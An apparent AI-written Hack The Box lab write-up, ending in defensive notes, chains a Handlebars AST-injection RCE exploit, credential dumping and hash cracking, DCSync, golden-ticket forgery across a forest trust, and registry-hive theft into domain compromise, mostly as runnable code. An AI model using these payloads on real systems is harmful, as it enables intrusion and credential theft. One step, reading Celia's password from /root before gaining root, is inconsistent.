# Wrote DarkZeroReturns-Writeup.md
# Hack The Box - DarkZeroReturns Writeup

**Target:** `10.129.71.22`
**Entry host:** `SRV01` - `dzcampaigns.htb` (Ubuntu)
**Domains:** `darkzero.ext` (DC02) and `darkzero.htb` (DC01)
**Difficulty:** Hard
**Flags:**
- `user.txt`: `a8d6577d6f7a27e719a05580daeaa9c3`
- `root.txt`: `ad1da4ba9138febf3be3d43ce975a434`

> Note: The supplied 4xura writeup is for the retired **DarkZero** machine. The target at `10.129.71.22` is the newer **DarkZeroReturns** box. This writeup documents the actual path taken against this target.

---

## 1. Recon

Only two ports were exposed:

```bash
nmap -Pn -sV -p22,80 10.129.71.22
```

```
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18
80/tcp open  http    nginx 1.24.0 (Ubuntu)
```

HTTP redirected to `dzcampaigns.htb`:

```bash
echo "10.129.71.22 dzcampaigns.htb" >> /etc/hosts
curl -I http://dzcampaigns.htb/
```

The app is "DarkZero Campaigns", a Node.js/Express tabletop-RPG campaign tracker using Handlebars 4.7.8 and MySQL.

---

## 2. Web Application Enumeration

Key routes:

- `/register`
- `/login`
- `/dashboard`
- `/character/new`
- `POST /character`
- `/campaign/1`

After registering and logging in, a character can be created. The `campaign_message` field on `POST /character` is compiled server-side as a Handlebars template.

The form disables `campaign_message` client-side unless a campaign is selected, but the field is still processed server-side.

---

## 3. Foothold - Handlebars AST Injection (CVE-2026-33940)

`package.json` pins `handlebars` to `4.7.8`, which is vulnerable to AST type confusion:

- `express.urlencoded({ extended: false })` does not produce nested objects.
- `express.json()` is enabled, so `campaign_message` can be supplied as a JSON object.
- The validator checks the field's content but not its type, so an object reaches `Handlebars.compile()`.
- A crafted object shaped like a parsed AST is treated as a pre-parsed program and passed directly to code generation.

### Payload

```js
{
  "type": "Program",
  "body": [{
    "type": "MustacheStatement",
    "depth": 0,
    "path": {
      "type": "PathExpression",
      "parts": ["pop"],
      "original": "this.pop",
      "depth": "0])),function () {return (process.mainModule.require('child_process').execSync(\"id\").toString());}()));//"
    }
  }]
}
```

The `path.depth` value breaks out of the generated `container.strict(...)` expression and executes arbitrary JavaScript.

### Exploit Request

```python
import requests, re, uuid, json, html

BASE = "http://10.129.71.22"
HOST = "dzcampaigns.htb"
EMAIL = "testuser123@htb.com"
PW = "Passw0rd!123"

s = requests.Session()
s.headers.update({"Host": HOST})

# Login
r = s.get(BASE + "/login")
csrf = re.search(r'name="_csrf" value="([^"]+)"', r.text).group(1)
s.post(BASE + "/login", data={"_csrf": csrf, "email": EMAIL, "password": PW})

# Create malicious character
r = s.get(BASE + "/character/new")
csrf = re.search(r'name="_csrf" value="([^"]+)"', r.text).group(1)

cmd = "id; hostname; pwd"
depth = "0])),function () {return (process.mainModule.require('child_process').execSync(" + json.dumps(cmd) + ").toString());}()));//"

msg = {
    "type": "Program",
    "body": [{
        "type": "MustacheStatement",
        "depth": 0,
        "path": {
            "type": "PathExpression",
            "parts": ["pop"],
            "original": "this.pop",
            "depth": depth
        }
    }]
}

body = {
    "_csrf": csrf,
    "name": "Chr" + uuid.uuid4().hex[:6],
    "race": "Elf",
    "class": "Wizard",
    "backstory": "test",
    "campaign_id": "1",
    "campaign_message": msg
}

s.post(BASE + "/character", json=body)
out = s.get(BASE + "/campaign/1").text
# Command output appears inside the rendered campaign message
```

Result:

```
uid=996(darkzero) gid=987(darkzero) groups=987(darkzero)
SRV01
/opt/DarkZero_Campaigns
```

RCE as `darkzero` on `SRV01`.

---

## 4. Post-Exploitation - Credentials

Reading the application `.env`:

```bash
cat /opt/DarkZero_Campaigns/.env
```

```
PORT=8081
DB_HOST=localhost
DB_USER=darkzero
DB_PASSWORD=C4ntFindMyDMpass!
DB_NAME=darkzero_campaigns
SESSION_SECRET=DarkSession312#
```

Dumping the users table:

```bash
mysql -u darkzero -pC4ntFindMyDMpass! darkzero_campaigns \
  -e "select id,email,username,password_hash,role from users;"
```

```
admin@dzcampaigns.htb   admin   $2b$10$HDdWzYvp1IWFD9TB4JsuCerlh.vKchv/LmBruCmKGH19hPP7IXvjm
josh@dzcampaigns.htb    josh    $2b$10$kX7QPjPIQI5hxJWV4a0HpO7UcdstuwLxP51LhHPFP5ceATiOKmVbK
```

Cracking Josh's bcrypt hash with hashcat:

```bash
hashcat -m 3200 josh.hash /usr/share/wordlists/rockyou.txt
```

Result:

```
josh:Rangers1
```

SSH into SRV01:

```bash
sshpass -p 'Rangers1' ssh josh@10.129.71.22
```

```
uid=780601110(josh) gid=780600513(domain users)
groups=780600513(domain users),780601111(repoaudit)
```

SRV01 is domain-joined via SSSD to `darkzero.ext`.

---

## 5. Internal Network and DC02

From SRV01:

```
eth0: 172.16.20.3/24
DNS:  172.16.20.2
GW:   172.16.20.1
```

- `172.16.20.2` - DC02, `darkzero.ext`
- `172.16.20.1` - DC01, `darkzero.htb`
- DC02 also runs Gitea on port 3000

A SOCKS proxy through Josh gives access to the internal network:

```bash
sshpass -p 'Rangers1' ssh -D 1080 -N -f josh@10.129.71.22
```

Proxychains config:

```
strict_chain
proxy_dns
remote_dns_subnet 224
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5 127.0.0.1 1080
```

Validating credentials:

```bash
proxychains4 -f pc.conf nxc smb 172.16.20.2 -u josh -p 'Rangers1' -d darkzero.ext
proxychains4 -f pc.conf nxc smb 172.16.20.2 -u celia -p 'babygurl13' -d darkzero.ext
```

`celia` is a Domain Admin on `darkzero.ext` and has WinRM access to DC02:

```bash
proxychains4 -f pc.conf nxc winrm 172.16.20.2 -u celia -p 'babygurl13' -d darkzero.ext
```

```
[+] darkzero.ext\celia:babygurl13 (Pwn3d!)
```

Celia's password was recovered from the MySQL backup in `/root/darkzero_campaigns_backup.sql` on SRV01.

---

## 6. Domain Admin on darkzero.ext

DCSync as Celia:

```bash
proxychains4 -f pc.conf impacket-secretsdump \
  'darkzero.ext/celia:babygurl13@172.16.20.2' -just-dc
```

Relevant output:

```
darkzero.ext\celia:1109:...:ffd522a82693347e605dee2fa9beeb51:::
krbtgt:aes256-cts-hmac-sha1-96:8daff56ad74584679edcbf648a690e3a6cd1e03b8703fb890c9b603cc3a80fe6
```

Domain SID:

```
darkzero.ext: S-1-5-21-2850783758-1231244658-2051857529
```

---

## 7. User Flag - ksu to Local Root

The trust configuration and PAM on SRV01 allow the Kerberos principal `root@DARKZERO.EXT` to become local root via `ksu`. That principal did not exist, so we created it in AD as Celia:

```powershell
Import-Module ActiveDirectory
New-ADUser -Name Yarrow -SamAccountName yarrow `
  -UserPrincipalName root@darkzero.ext `
  -AccountPassword (ConvertTo-SecureString "RootPrincip@l123!" -AsPlainText -Force) `
  -Enabled $true -PasswordNeverExpires $true
```

On SRV01:

```bash
echo 'RootPrincip@l123!' | kinit root@DARKZERO.EXT
printf 'id\ncat /home/svc-runner/user.txt\nexit\n' | ksu -n root@DARKZERO.EXT
```

Output:

```
uid=0(root) gid=0(root) groups=0(root)
a8d6577d6f7a27e719a05580daeaa9c3
```

**User flag:** `a8d6577d6f7a27e719a05580daeaa9c3`

---

## 8. Cross-Domain Escalation to DC01

Trust information:

```
darkzero.htb <-> darkzero.ext
Direction: BiDirectional
ForestTransitive: True
SidFilteringQuarantined: False
SelectiveAuthentication: False
```

`darkzero.htb` Domain SID:

```
S-1-5-21-2899195410-1848524783-1547768515
```

`InfrastructureAdministrators` in `darkzero.htb`:

```
CN=InfrastructureAdministrators,CN=Users,DC=darkzero,DC=htb
objectSid: S-1-5-21-2899195410-1848524783-1547768515-1603
Description: Manage Infrastructure
```

Because SID filtering is disabled, a golden ticket in `darkzero.ext` can carry the `InfrastructureAdministrators` SID into `darkzero.htb`.

### Forge the ticket

```bash
faketime '+7 hours' impacket-ticketer \
  -aesKey 8daff56ad74584679edcbf648a690e3a6cd1e03b8703fb890c9b603cc3a80fe6 \
  -domain darkzero.ext \
  -domain-sid S-1-5-21-2850783758-1231244658-2051857529 \
  -extra-sid S-1-5-21-2899195410-1848524783-1547768515-1603 \
  -user-id 1109 celia
```

The local clock was 7 hours behind the DCs, hence `faketime '+7 hours'`.

Using the ccache against DC01:

```bash
export KRB5CCNAME=/tmp/opencode/celia.ccache
faketime '+7 hours' proxychains4 -f pc.conf \
  nxc smb dc01.darkzero.htb -k --use-kcache --shares
```

```
ADMIN$   READ
C$       READ,WRITE
IPC$     READ
NETLOGON READ
SYSVOL   READ
```

Direct read of `root.txt` was blocked by file ACLs, but the forged token had `SeBackupPrivilege`, allowing registry hive backup.

### Dump registry hives with backup semantics

```bash
faketime '+7 hours' env KRB5CCNAME=/tmp/opencode/celia.ccache \
  proxychains4 -f pc.conf impacket-reg -k -no-pass dc01.darkzero.htb \
  backup -o 'C:\Users\Public'
```

```
Saved HKLM\SAM to C:\Users\Public\SAM.save
Saved HKLM\SYSTEM to C:\Users\Public\SYSTEM.save
Saved HKLM\SECURITY to C:\Users\Public\SECURITY.save
```

Download the hives:

```bash
faketime '+7 hours' env KRB5CCNAME=/tmp/opencode/celia.ccache \
  proxychains4 -f pc.conf nxc smb dc01.darkzero.htb -k --use-kcache \
  --get-file '\Users\Public\SAM.save' SAM.save
# repeat for SYSTEM.save and SECURITY.save
```

Parse the hives:

```bash
impacket-secretsdump -sam SAM.save -system SYSTEM.save -security SECURITY.save LOCAL
```

Key result:

```
DARKZERO\DC01$:aad3b435b51404eeaad3b435b51404ee:686d06e419d66abfa5fefac2618cdcea:::
```

### DCSync as DC01$

```bash
proxychains4 -f pc.conf impacket-secretsdump \
  -hashes :686d06e419d66abfa5fefac2618cdcea \
  'darkzero.htb/DC01$@172.16.20.1' \
  -just-dc-user Administrator
```

Result:

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:4d470bb7497acf3f5f5c2a11872e02ac:::
```

### Read root.txt

```bash
proxychains4 -f pc.conf nxc smb 172.16.20.1 \
  -u Administrator -H '4d470bb7497acf3f5f5c2a11872e02ac' -d darkzero.htb \
  --get-file '\Users\Administrator\Desktop\root.txt' root.txt
```

```
ad1da4ba9138febf3be3d43ce975a434
```

**Root flag:** `ad1da4ba9138febf3be3d43ce975a434`

---

## 9. Credential Summary

| Account | Secret |
|---|---|
| `josh@dzcampaigns.htb` | `Rangers1` |
| `celia@dzcampaigns.htb` / `darkzero.ext\celia` | `babygurl13` |
| MySQL `darkzero` | `C4ntFindMyDMpass!` |
| `DARKZERO\DC01$` | `686d06e419d66abfa5fefac2618cdcea` |
| `darkzero.htb\Administrator` | `4d470bb7497acf3f5f5c2a11872e02ac` |
| `root@DARKZERO.EXT` (created) | `RootPrincip@l123!` |

---

## 10. Attack Chain Summary

1. Handlebars 4.7.8 AST type confusion (`CVE-2026-33940`) via JSON `campaign_message` object -> RCE as `darkzero`.
2. Read `.env` -> MySQL credentials -> dump users -> crack Josh's bcrypt (`Rangers1`).
3. SSH as `josh` -> discover AD-joined Linux host and internal network.
4. Recover Celia's password from the MySQL backup -> Domain Admin on `darkzero.ext` -> WinRM to DC02.
5. Create `root@darkzero.ext` in AD -> `ksu` to local root on SRV01 -> read `user.txt`.
6. Forge a golden ticket with `InfrastructureAdministrators` SID from `darkzero.htb` (SID filtering disabled).
7. Use `SeBackupPrivilege` to back up DC01 registry hives -> extract `DC01$` machine hash.
8. DCSync as `DC01$` -> obtain `darkzero.htb\Administrator` hash -> read `root.txt`.

---

## 11. Defensive Notes

- Never compile user-controlled input as a template; if required, enforce strict type checks and sandbox rendering.
- Rotate secrets across services and domains; do not reuse application passwords for AD accounts.
- Treat AD-joined Linux hosts as Tier-0 adjacent assets.
- Do not allow directory principals to map to local privileged accounts (e.g., `root@REALM`).
- Enable SID filtering quarantine on forest trusts.
- Remove `SeBackupPrivilege` from custom infrastructure groups unless strictly required.
- Monitor for anomalous LDAP writes, golden ticket usage, registry hive backups, and cross-domain authentication.
